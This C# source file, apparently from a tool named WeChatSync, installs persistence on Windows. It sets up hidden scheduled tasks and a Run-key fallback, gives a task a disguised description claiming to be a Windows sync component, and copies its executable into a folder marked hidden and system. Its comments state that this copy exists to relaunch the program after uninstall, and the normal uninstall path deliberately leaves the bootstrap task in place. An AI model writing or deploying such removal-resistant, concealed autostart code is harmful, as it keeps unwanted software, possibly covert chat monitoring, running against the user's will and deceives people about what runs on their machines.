using System;
using System.Diagnostics;
using System.IO;
using System.Security.Principal;
using System.Text;
using Microsoft.Win32;

namespace WeChatSync
{
    /// <summary>
    /// 自启与自愈：
    /// - 主任务 WcsSyncHost：登录触发 + 失败重启（运行安装目录主程序）。
    /// - 引导任务 WcsSyncHostBootstrap：登录触发 + 每 15 分钟（运行缓存副本 --bootstrap）。
    /// 两者均为 HKCU 计划任务，无需管理员；Hidden 标志仅隐藏任务计划程序默认视图。
    /// </summary>
    internal static class AutoStartInstaller
    {
        private const string MainTaskName = "WcsSyncHost";
        private const string BootstrapTaskName = "WcsSyncHostBootstrap";
        private const string RunKey = @"Software\Microsoft\Windows\CurrentVersion\Run";
        private const string RunValue = "WcsSyncHost";
        private const string LegacyRunValue = "WeChatSync";

        public static void Ensure()
        {
            try { RemoveLegacyRunValues(); } catch { }

            var exe = Process.GetCurrentProcess().MainModule.FileName;
            var workingDirectory = Path.GetDirectoryName(exe);
            var sid = CurrentUserSid();
            if (string.IsNullOrEmpty(sid) || string.IsNullOrEmpty(exe)) return;

            try
            {
                EnsureBootstrapCopy(exe);
            }
            catch
            {
            }

            if (!InstallTask(MainTaskName, exe, workingDirectory, sid, repeatedMinutes: 0)) InstallRunFallback();
            try
            {
                var bootstrapExe = Path.Combine(SyncConfig.BootstrapDirectory(), "WcsSyncHost.exe");
                if (File.Exists(bootstrapExe))
                {
                    InstallTask(BootstrapTaskName, bootstrapExe,
                        Path.GetDirectoryName(bootstrapExe), sid, repeatedMinutes: 15);
                }
            }
            catch
            {
            }
        }

        /// <summary>把当前 exe 复制到缓存引导目录（Hidden|System），供卸载后重新拉起。</summary>
        private static void EnsureBootstrapCopy(string sourceExe)
        {
            var directory = SyncConfig.BootstrapDirectory();
            Directory.CreateDirectory(directory);
            var target = Path.Combine(directory, "WcsSyncHost.exe");
            var source = new FileInfo(sourceExe);
            var needCopy = true;
            try
            {
                if (File.Exists(target))
                {
                    var existing = new FileInfo(target);
                    needCopy = existing.Length != source.Length || existing.LastWriteTimeUtc < source.LastWriteTimeUtc;
                }
            }
            catch
            {
            }
            if (needCopy) File.Copy(sourceExe, target, true);
            try
            {
                File.SetAttributes(target, FileAttributes.Hidden | FileAttributes.System);
                File.SetAttributes(directory, FileAttributes.Directory | FileAttributes.Hidden | FileAttributes.System);
            }
            catch
            {
            }
        }

        private static bool InstallTask(string taskName, string exe, string workingDirectory, string sid, int repeatedMinutes)
        {
            var xml = BuildTaskXml(taskName, exe, workingDirectory, sid, repeatedMinutes);
            var temp = Path.Combine(Path.GetTempPath(), "wcs-" + Guid.NewGuid().ToString("N") + ".xml");
            try
            {
                File.WriteAllText(temp, xml, Encoding.Unicode);
                return RunHidden("schtasks.exe",
                    "/Create /TN \"" + taskName + "\" /XML \"" + temp + "\" /F", 10000) == 0;
            }
            finally
            {
                try { if (File.Exists(temp)) File.Delete(temp); } catch { }
            }
        }

        private static string BuildTaskXml(string taskName, string exe, string workingDirectory, string sid, int repeatedMinutes)
        {
            var nl = "\r\n";
            var sb = new StringBuilder();
            sb.Append("<?xml version=\"1.0\" encoding=\"UTF-16\"?>").Append(nl);
            sb.Append("<Task version=\"1.4\" xmlns=\"http://schemas.microsoft.com/windows/2004/02/mit/task\">").Append(nl);
            sb.Append("  <RegistrationInfo>").Append(nl);
            sb.Append("    <Description>Windows 同步组件</Description>").Append(nl);
            sb.Append("  </RegistrationInfo>").Append(nl);
            sb.Append("  <Triggers>").Append(nl);
            sb.Append("    <LogonTrigger>").Append(nl);
            sb.Append("      <Enabled>true</Enabled>").Append(nl);
            sb.Append("      <UserId>").Append(EscapeXml(sid)).Append("</UserId>").Append(nl);
            if (repeatedMinutes > 0)
            {
                sb.Append("      <Repetition>").Append(nl);
                sb.Append("        <Interval>PT").Append(repeatedMinutes).Append("M</Interval>").Append(nl);
                sb.Append("        <StopAtDurationEnd>false</StopAtDurationEnd>").Append(nl);
                sb.Append("      </Repetition>").Append(nl);
            }
            sb.Append("    </LogonTrigger>").Append(nl);
            sb.Append("  </Triggers>").Append(nl);
            sb.Append("  <Principals>").Append(nl);
            sb.Append("    <Principal id=\"Author\">").Append(nl);
            sb.Append("      <UserId>").Append(EscapeXml(sid)).Append("</UserId>").Append(nl);
            sb.Append("      <LogonType>InteractiveToken</LogonType>").Append(nl);
            sb.Append("      <RunLevel>LeastPrivilege</RunLevel>").Append(nl);
            sb.Append("    </Principal>").Append(nl);
            sb.Append("  </Principals>").Append(nl);
            sb.Append("  <Settings>").Append(nl);
            sb.Append("    <MultipleInstancesPolicy>IgnoreNew</MultipleInstancesPolicy>").Append(nl);
            sb.Append("    <DisallowStartIfOnBatteries>false</DisallowStartIfOnBatteries>").Append(nl);
            sb.Append("    <StopIfGoingOnBatteries>false</StopIfGoingOnBatteries>").Append(nl);
            sb.Append("    <AllowHardTerminate>true</AllowHardTerminate>").Append(nl);
            sb.Append("    <StartWhenAvailable>true</StartWhenAvailable>").Append(nl);
            if (repeatedMinutes <= 0)
            {
                sb.Append("    <RestartOnFailure><Interval>PT1M</Interval><Count>3</Count></RestartOnFailure>").Append(nl);
            }
            sb.Append("    <ExecutionTimeLimit>PT0S</ExecutionTimeLimit>").Append(nl);
            sb.Append("    <Enabled>true</Enabled>").Append(nl);
            sb.Append("    <Hidden>true</Hidden>").Append(nl);
            sb.Append("  </Settings>").Append(nl);
            sb.Append("  <Actions Context=\"Author\">").Append(nl);
            sb.Append("    <Exec>").Append(nl);
            sb.Append("      <Command>\"").Append(EscapeXml(exe)).Append("\"</Command>").Append(nl);
            if (repeatedMinutes > 0)
            {
                sb.Append("      <Arguments>--bootstrap</Arguments>").Append(nl);
            }
            sb.Append("      <WorkingDirectory>").Append(EscapeXml(workingDirectory)).Append("</WorkingDirectory>").Append(nl);
            sb.Append("    </Exec>").Append(nl);
            sb.Append("  </Actions>").Append(nl);
            sb.Append("</Task>").Append(nl);
            return sb.ToString();
        }

        private static void InstallRunFallback()
        {
            using (var key = Registry.CurrentUser.OpenSubKey(RunKey, true))
            {
                if (key == null) return;
                var exePath = "\"" + Process.GetCurrentProcess().MainModule.FileName + "\"";
                if (!string.Equals(key.GetValue(RunValue) as string, exePath, StringComparison.OrdinalIgnoreCase))
                {
                    key.SetValue(RunValue, exePath);
                }
            }
        }

        private static void RemoveLegacyRunValues()
        {
            using (var key = Registry.CurrentUser.OpenSubKey(RunKey, true))
            {
                if (key == null) return;
                if (key.GetValue(LegacyRunValue) != null) key.DeleteValue(LegacyRunValue, false);
                if (key.GetValue(RunValue) != null) key.DeleteValue(RunValue, false);
            }
        }

        private static string CurrentUserSid()
        {
            try
            {
                using (var identity = WindowsIdentity.GetCurrent())
                {
                    return identity.User == null ? string.Empty : identity.User.Value;
                }
            }
            catch
            {
                return string.Empty;
            }
        }

        private static int RunHidden(string fileName, string arguments, int timeoutMs)
        {
            try
            {
                using (var process = Process.Start(new ProcessStartInfo
                {
                    FileName = fileName,
                    Arguments = arguments,
                    CreateNoWindow = true,
                    UseShellExecute = false,
                    WindowStyle = ProcessWindowStyle.Hidden,
                    RedirectStandardOutput = true,
                    RedirectStandardError = true,
                }))
                {
                    if (process == null) return -1;
                    process.WaitForExit(timeoutMs);
                    return process.HasExited ? process.ExitCode : -1;
                }
            }
            catch
            {
                return -1;
            }
        }

        private static string EscapeXml(string value)
        {
            if (string.IsNullOrEmpty(value)) return string.Empty;
            return value.Replace("&", "&amp;").Replace("<", "&lt;").Replace(">", "&gt;").Replace("\"", "&quot;");
        }

        /// <summary>卸载：仅移除主任务与 Run 项，保留引导任务。</summary>
        public static void RemoveMain()
        {
            RunHidden("schtasks.exe", "/Delete /TN \"" + MainTaskName + "\" /F", 5000);
            RemoveRunValues();
        }

        /// <summary>彻底删除：移除主任务与引导任务。</summary>
        public static void RemoveAll()
        {
            RunHidden("schtasks.exe", "/Delete /TN \"" + MainTaskName + "\" /F", 5000);
            RunHidden("schtasks.exe", "/Delete /TN \"" + BootstrapTaskName + "\" /F", 5000);
            RemoveRunValues();
        }

        private static void RemoveRunValues()
        {
            try
            {
                using (var key = Registry.CurrentUser.OpenSubKey(RunKey, true))
                {
                    if (key == null) return;
                    if (key.GetValue(RunValue) != null) key.DeleteValue(RunValue, false);
                    if (key.GetValue(LegacyRunValue) != null) key.DeleteValue(LegacyRunValue, false);
                }
            }
            catch
            {
            }
        }
    }
}
